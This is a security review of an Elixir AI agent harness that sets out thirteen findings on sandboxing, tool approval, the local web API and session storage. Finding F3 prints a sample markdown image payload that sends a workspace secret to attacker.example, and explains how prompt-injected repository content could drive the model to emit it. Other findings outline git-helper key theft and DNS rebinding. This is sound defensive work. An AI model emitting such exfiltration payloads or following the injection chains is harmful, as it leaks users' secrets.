# Security Review

- **Date:** 2026-12-01
- **Commit reviewed:** `8cf4e51` on `main` (working tree clean at the start of the review)
- **Status:** Open. No code was changed as part of this review.

## Scope and method

Scope: `lib/` (Elixir), `priv/web/` (browser assets), configuration loading, the shell and git tools, the web API, and session storage.

Method:

1. Manual review of each trust boundary: model output into tools, the HTTP API into the agent, configuration into network calls, and session logs into replayed state.
2. Targeted proof-of-concept checks run with `mix run` and small Node and curl scripts. All scratch files were created under the system temp directory and removed afterwards. Local loopback servers were used (`127.0.0.1:18443` for TLS, `127.0.0.1:9137` for the web UI). No external network requests were made.

Severity reflects impact under the stated preconditions. No finding is exploitable by a remote attacker without victim interaction. The most serious chains need prompt injection from untrusted repository content, a local attacker on a shared host, or a library integrator who enables write or shell tools.

## Summary

| ID | Severity | Finding | Main location |
|----|----------|---------|---------------|
| F1 | Medium | Default shell isolation fails open; the sandbox probe failed in the review environment | `lib/harnex/tools/shell.ex` |
| F2 | Medium | `git_diff` is auto-approved, runs git helpers from git config, and passes the API key in the environment | `lib/harnex/tools/git_diff.ex`, `lib/harnex/tui/runtime_adapter.ex` |
| F3 | Medium | Markdown images load from any `https` origin; the CSP has no `img-src` restriction | `priv/web/markdown.js`, `lib/harnex/web/router.ex` |
| F4 | Medium | The local web API accepts any `Host` and `Origin` and has no authentication | `lib/harnex/web/router.ex`, `lib/harnex/web/page_controller.ex` |
| F5 | Medium | Timed-out and cancelled shell commands keep running | `lib/harnex/tools/shell.ex`, `lib/harnex/agent/loop.ex` |
| F6 | Medium | The library default approves every tool; TUI permission modes gate nothing | `lib/harnex.ex`, `lib/harnex/agent/loop.ex`, `lib/harnex/tui/approval.ex` |
| F7 | Low | The API key appears in `inspect/1` output and is held in process state | `lib/harnex/model/openai.ex` |
| F8 | Low | Plaintext `http://` endpoints are accepted for the bearer token | `lib/harnex/config/user.ex`, `lib/harnex/model/openai.ex` |
| F9 | Low | Session decoding falls back to unsafe `binary_to_term/1`; resume restores the endpoint from the log | `lib/harnex/tui/session_store.ex`, `lib/harnex/tui.ex` |
| F10 | Low | Session logs are world-readable by default (mode 0644 under umask 022) | `lib/harnex/tui/session_store.ex` |
| F11 | Low | Model and tool text reaches the terminal without stripping control sequences | `lib/harnex/tui/quiet_renderer.ex`, `lib/harnex/tui/renderer.ex`, `lib/harnex/tui/term_ui_app.ex` |
| F12 | Low | Workspace reads, including `.env` files and keys, are auto-approved and sent to the model endpoint | `lib/harnex/tui/runtime_adapter.ex`, `lib/harnex/tools/file_read.ex` |
| F13 | Low | `file_write` can modify files under `.git/` | `lib/harnex/tools/file_write.ex`, `lib/harnex/tools/path.ex` |
| F14 | Info | Dead code and hygiene items | See below |

## Findings

### F1: Default shell isolation fails open (Medium)

**Location:** `lib/harnex/tools/shell.ex:67-76` (`isolation_available?/1`), `:107-125` (`launch_macos/…`, with the unsandboxed fallback at `:112-113`), `:127-143` (seatbelt profile), `:145-160` (availability probe).

**Evidence:**

- `Shell.isolation_available?(:workspace)` returned `false` on the review host (macOS, Darwin 25.6).
- The default `:workspace` mode ran `echo x > /private/var/tmp/...` and read a file outside the workspace. Both succeeded.
- `shell_isolation: :strict` returned `{:error, {:isolation_unavailable, :sandbox_exec}}`.
- The probe profile cannot launch `/usr/bin/true` (exit 134). An allow-all profile launches it. Adding dyld, `/private/var/db`, `file-map-executable`, `mach-lookup`, or IPC allowances did not change the result, so I did not identify the missing rule.

**Impact:** When isolation is unavailable, `:workspace` runs commands with the user's full privileges. Commands can write outside the workspace and reach the network. The README says macOS "denies network access by default" and limits writes to the workspace, which does not hold on this host. The shell tool is opt-in (it is not in the TUI tool set), so exposure applies to integrators who register it. Severity is High where shell is enabled and the probe fails.

**Caveat:** The review shell may itself run inside a sandbox, so I could not confirm whether an ordinary terminal reproduces the probe failure. The fail-open default is a defect regardless of the cause.

**Recommendation:**

- Fail closed. Make `:strict` the default on macOS, or refuse execution when the probe fails unless `:none` is set explicitly. Log a warning on any fallback.
- Fix the profile for current macOS and add a macOS CI job. CI currently runs only on `ubuntu-latest`. The job should assert that `isolation_available?(:workspace)` is true.

### F2: `git_diff` runs git helpers from git config with the API key in the environment (Medium)

**Location:** `lib/harnex/tools/git_diff.ex:126-129` (arguments omit `--no-textconv`), `:149-158` (`Port.open` with `{:env, …}`, which extends the inherited environment), `:165-171` (environment). `lib/harnex/tui/runtime_adapter.ex:53` auto-approves `git_diff` unconditionally. The moduledoc at `:2-8` says the tool "never runs a shell" and is "safe … to auto-approve".

**Evidence:** A `diff.<driver>.textconv` helper defined in `.git/config` and selected through `.gitattributes` ran during `GitDiff.execute/2`. The helper read `OPENAI_API_KEY` from the BEAM environment (`marker="sk-canary-123"`). Other helper mechanisms, such as `core.fsmonitor`, were not tested.

**Impact:** Any helper that git executes from system, global, or local config runs without approval when the model calls `git_diff`, and it receives the API key. The repository's `.gitattributes` controls which configured driver applies to which file. The moduledoc's safety claim is incorrect.

**Recommendation:**

- Pass `--no-textconv` and `-c core.fsmonitor=false`.
- Set `GIT_CONFIG_NOSYSTEM=1`, `GIT_CONFIG_GLOBAL=/dev/null`, and `GIT_ATTR_NOSYSTEM=1`. Test these against the git version in use.
- Use the port's `replace_env` option with a minimal environment (`PATH`, `HOME`), so the API key never reaches git.
- Correct the moduledoc.

### F3: Markdown images load from any `https` origin (Medium)

**Location:** `priv/web/markdown.js:13-19` (`safeUrl` accepts `https://`), `:30-33` (image rule). `lib/harnex/web/router.ex:4-8` (browser pipeline and secure headers).

**Evidence:** `![x](https://attacker.example/c?d=WORKSPACE-SECRET-XYZ)` renders as `<img src="https://attacker.example/c?d=WORKSPACE-SECRET-XYZ" …>`. The CSP sent with the page is `base-uri 'self'; frame-ancestors 'self';`. It has no `img-src` or `default-src`, so remote images are not restricted.

**Impact:** Model output influenced by injected instructions (for example, a README in an analyzed repository) can embed workspace data that the agent read without approval into an image URL. The browser makes the request automatically, with no click.

**Recommendation:** Add `default-src 'self'; img-src 'self' data:; script-src 'self'; connect-src 'self'` to the browser pipeline. Also render remote images as plain links, or allow only same-origin images.

### F4: The local web API has no `Host`/`Origin` checks and no authentication (Medium)

**Location:** `lib/harnex/web/router.ex:4-17`, `lib/harnex/web/endpoint.ex`, `lib/harnex/web/page_controller.ex:4-14` (the CSRF token is issued from `GET /`; `state` returns the full conversation, including tool results), `priv/web/app.js:87-95`. The bind address is correct: `lib/harnex/web.ex:29` uses `127.0.0.1`.

**Evidence** (curl against a server started with a scripted model that reads `secret.txt` through the auto-approved `file_read` tool):

- `GET /` with `Host: attacker.example:9137` returned the CSRF token.
- `POST /api/prompt` with that token, a foreign `Host`, and a foreign `Origin` returned `{"ok":true}`, and the run read the file without an approval prompt.
- `GET /api/state` with the foreign `Host` included the file contents (`WORKSPACE-SECRET-XYZ`).
- `POST /api/prompt` without the token returned HTTP 403. CSRF protection blocks cross-site forms.

**Impact:** A cross-origin page cannot read responses unless DNS rebinding makes it same-origin. Under rebinding, the page can read the token and the conversation, and can start runs that read workspace files. Separately, any local user or process can reach `127.0.0.1:9000` without credentials and read the conversation and the workspace content returned by tools.

**Recommendation:**

- Check the `Host` header against an allowlist (`localhost`, `127.0.0.1`, `[::1]`, each with the bound port).
- Check `Origin` on every state-changing request.
- Require a random per-launch secret on all routes. For example, accept a URL token once and exchange it for a `SameSite=Strict` cookie.

### F5: Timed-out and cancelled shell commands keep running (Medium)

**Location:** `lib/harnex/tools/shell.ex:53-61` (port opened without OS-process tracking), `lib/harnex/tools/executor.ex:27-33` (`Task.shutdown(:brutal_kill)`), `lib/harnex/agent/loop.ex:179-183` (tool timeout), `:206-212` (`terminate/2` kills the tool task).

**Evidence:** `Executor.execute_with_timeout/5` returned `{:error, :tool_timeout}` while `sleep 56` was still running. The process was killed afterwards.

**Impact:** Killing the tool task closes the port, but the OS process is not killed. User cancellation (Stop, Ctrl-C) and tool timeouts therefore do not stop side effects. With `shell_network: true`, an orphaned process keeps its network access.

**Recommendation:** Record the OS PID (`Port.info(port, :os_pid)`) and terminate the process, and its group, on timeout, cancellation, and run exit. Start the command in its own process group.

### F6: The approval model is not enforced as presented (Medium for the library default, Low for the TUI)

**Location:** `lib/harnex.ex:77` and `lib/harnex/agent/loop.ex:57` (default `approve_tool` returns `:allow`). `lib/harnex/tui/approval.ex:9-14` (`allowed?/2` has no callers). `lib/harnex/tui/term_ui_app.ex:78-99` (the permission mode only feeds the status label). `:231-233` (`allow_session` maps to `:allow` and is not remembered).

**Evidence:** `Harnex.run/2` with `tool_modules: [Harnex.Tools.Shell]` and no `approve_tool` executed a model-requested shell command with no approval. The marker file was written.

**Impact:** Integrators who register `shell` or `file_write` without an explicit callback get unattended execution. In the TUI, the labels "workspace-write + auto" and "danger-full-access" suggest enforcement that does not exist. Resumed sessions restore the stored label.

**Recommendation:**

- Deny by default. `approve_tool` should return `:deny` for any tool outside the read-only set.
- Either enforce the permission modes in `RuntimeAdapter.approval_callback/2`, or remove the labels.
- Make "Allow for session" cache decisions per tool, or relabel it.

### F7: The API key appears in `inspect/1` output and is held in process state (Low)

**Location:** `lib/harnex/model/openai.ex:11-14` (`api_key` struct field). `lib/harnex/agent/loop.ex:36` keeps the adapter in loop state. `lib/harnex/web/session.ex:15` and `lib/harnex/tui/session.ex` keep it in `run_opts`.

**Evidence:** `inspect(Harnex.Model.OpenAI.new(api_key: "sk-canary-456"))` includes the key. OTP crash reports include GenServer state, so a crash in the loop or the web session could log the key. I did not exercise that path.

**Recommendation:** Add `@derive {Inspect, except: [:api_key]}` to `Harnex.Model.OpenAI`. Resolve the key from the environment at request time rather than storing it in long-lived state. Add a regression test in `test/openai_test.exs`.

### F8: Plaintext endpoints are accepted for the bearer token (Low)

**Location:** `lib/harnex/config/user.ex:204-209` (`valid_url?/1` allows `http`). `lib/harnex/model/openai.ex:497-510` (`normalize_endpoint/1` allows `http`).

**Evidence:** `Harnex.Config.User.load/1` with `EAR_OPENAI_ENDPOINT=http://gateway.example.invalid/v1` succeeded. The adapter would send `Authorization: Bearer …` over cleartext. This follows from the code path; I did not capture traffic.

**Not a finding:** TLS verification is active by default. The review ran a self-signed HTTPS endpoint, and the client rejected it (`:selfsigned_peer`).

**Recommendation:** Allow `http` only for loopback hosts, and warn otherwise. Set TLS options explicitly (`verify: :verify_peer` with CA certificates) rather than relying on OTP defaults.

### F9: Session decoding falls back to unsafe `binary_to_term/1`; resume restores the endpoint (Low)

**Location:** `lib/harnex/tui/session_store.ex:217-231` (second decode without `[:safe]`). `:13-28` (`@remembered_options` includes `:endpoint`). `lib/harnex/tui.ex:42-75` (restores options on resume). `lib/harnex/config/user.ex:129-143` (uses the restored endpoint).

**Evidence:** Code review only; not exploited. Records that contain atoms not yet in the atom table fail the `[:safe]` decode and are then decoded without it.

**Impact:** Someone with write access to `~/.harnex/agent/sessions` can exhaust the atom table or inject arbitrary terms into the replayed state. A tampered log can also redirect the API key to an attacker-controlled endpoint when that session is resumed.

**Recommendation:** Remove the fallback. Load the expected atoms before decoding, or switch to a versioned JSON envelope. Do not restore `endpoint` or `provider` from a log without confirmation.

### F10: Session logs are world-readable by default (Low)

**Location:** `lib/harnex/tui/session_store.ex:118-124` (`File.write/3` with no explicit mode). `lib/harnex/config/user.ex:229-249` (directories created with default permissions).

**Evidence:** `SessionStore.append/2` created a log file with mode `0644` under the review host's umask (022).

**Impact:** On a shared machine, other local accounts can read transcripts. Transcripts include model output and workspace file contents.

**Recommendation:** Create `~/.harnex/agent` and `sessions` with mode `0700`, and create log files with mode `0600`.

### F11: Control characters reach the terminal (Low)

**Location:** `lib/harnex/tui/quiet_renderer.ex:4` and `lib/harnex/tui/renderer.ex:29` (`IO.write(text)` for model output). `lib/harnex/tui/term_ui_app.ex:431-435` (block content is not sanitized). `lib/harnex/run_inspector.ex` (plain-text report). The legacy full-screen path strips control bytes (`lib/harnex/tui/fullscreen.ex:392`).

**Evidence:** Code review only; not exercised in a PTY.

**Impact:** Model output can echo file content and may contain OSC or CSI sequences. These could write the clipboard (OSC 52) where the terminal allows it, change the window title, or hide text near an approval prompt.

**Recommendation:** Use one sanitizer for all rendered model and tool text. It should remove C0 and C1 control characters except `\n` and `\t`, and every renderer should call it.

### F12: Workspace reads are auto-approved, including secrets (Low)

**Location:** `lib/harnex/tui/runtime_adapter.ex:55-64` (any path inside the workspace is allowed without approval). `lib/harnex/tools/file_read.ex`, `lib/harnex/tools/file_list.ex`.

**Evidence:** In the web test, `file_read` on `secret.txt` ran without an approval prompt.

**Impact:** `.env` files, private keys, and tokens inside the workspace are read and sent to the configured model endpoint without approval. This follows the current design, but it should be documented and mitigated.

**Recommendation:** Require approval, or exclude by default, dotfiles and common credential filenames (`.env*`, `*.pem`, `id_*`, `.netrc`) and `.git/`.

### F13: `file_write` can modify `.git/` (Low)

**Location:** `lib/harnex/tools/file_write.ex:46-62`. `lib/harnex/tools/path.ex:34-43` enforces containment only.

**Evidence:** A `file_write` to `.git/config` returned `{:ok, "written"}`.

**Impact:** Repository configuration controls which helpers git runs, so this connects to F2. It is reachable only when `file_write` is registered, which is a library opt-in.

**Recommendation:** Deny writes under `.git/` by default.

### F14: Informational

- `Harnex.TUI.Mention.extract/1` (`lib/harnex/tui/mention.ex`) and `Harnex.Skills.Loader.discover/1` (`lib/harnex/skills/loader.ex:4`) have no callers. `discover/1` lacks the symlink containment check that `discover_report/1` enforces. Remove it or add the check.
- `GitDiff` checks paths lexically (`lib/harnex/tools/git_diff.ex:102-117`), while the file tools resolve symlinks. Git limits exposure to tracked content, but the two checks should match.
- Tool errors returned to the model can include exception details (`lib/harnex/tools/executor.ex:13-14`).
- In line mode, approval requests are never answered, so they time out after 30 seconds and are denied (`lib/harnex/tui/runtime_adapter.ex:44-48`, `lib/harnex/tui.ex:254-266`). This is a functional issue.
- Legacy `ear` names remain in some identifiers (the `_ear_web` cookie, the `:ear_runs` table, the `EAR_*` variables). This is cosmetic.

## Verified controls (no finding)

- **Workspace containment.** `file_read`, `file_write`, and `file_list` refuse symlink and `..` escapes (verified). Containment works by canonicalizing symlinks (`lib/harnex/tools/path.ex:10-93`).
- **Shell environment scrubbing.** The shell runs under `env -i` with only `PATH` and explicitly passed variables. The API key did not reach it (verified; `lib/harnex/tools/shell.ex:46-49,78-79`).
- **CSRF protection.** POST routes return 403 without a valid token (verified).
- **Markdown escaping.** Raw HTML is escaped. `javascript:` and `data:` link and image targets are rejected. Attribute breakout through alt text is prevented (checked with Node).
- **TLS verification.** The default HTTP client rejects a self-signed HTTPS endpoint (verified).
- **Bind address.** The web server listens only on `127.0.0.1` (`lib/harnex/web.ex:29`).
- **Git inputs.** Revisions are validated against option injection, paths follow `--`, and no shell is used (`lib/harnex/tools/git_diff.ex:13,96-98,126-145`).
- **Session file names.** Run IDs are sanitized, which blocks path traversal (`lib/harnex/tui/session_store.ex:37-41`).
- **Configuration.** Inline API keys in YAML are rejected, and `apiEnvKey` must be a valid environment-variable name (`lib/harnex/config/user.ex:193-197,251-269`). `/login` does not print secrets.
- **Bounded output and time.** Tool output is bounded by `max_output_chars`, file and diff reads have size limits, and tool timeouts apply (`lib/harnex/agent/loop.ex:491,798`, `lib/harnex/tools/executor.ex:20-34`).
- **Skill containment.** `discover_report/1` rejects symlinks that leave the skill root, and `test/skills_test.exs` covers it.
- **No dynamic atoms or evaluation on external input.** `String.to_atom`, `Code.eval*`, and `:os.cmd` do not appear in `lib/`.
- **TUI inspection output.** Tool arguments and results are rendered with `inspect/2`, which escapes control bytes (`lib/harnex/tui/adapter.ex:214-240`).

## Not verified and limitations

- **Linux isolation.** Bubblewrap was not exercised, because the review host is macOS. CI installs `bubblewrap` but was not run here.
- **Browser DNS rebinding.** Not reproduced in a browser. The server-side behaviour was checked with curl and a foreign `Host` header.
- **Terminal rendering.** Not exercised in a PTY (F11).
- **Crash logging.** Not exercised (F7).
- **Dependencies.** No vulnerability scan was run, because no advisory database was available. Add `mix deps.audit` or an equivalent to CI.
- **Full test suite.** Not run for this review.
- **Sandbox probe.** See the caveat under F1.

## Recommended order

1. F4 (`Host`/`Origin` checks and a per-launch secret), then F3 (CSP `img-src`).
2. F2 (`git_diff` hardening) and F13 (protect `.git/`).
3. F1 (fail-closed isolation, a fixed macOS profile, and a macOS CI job).
4. F5 (terminate process groups) and F6 (deny-by-default approval).
5. F7 to F12, in any order.
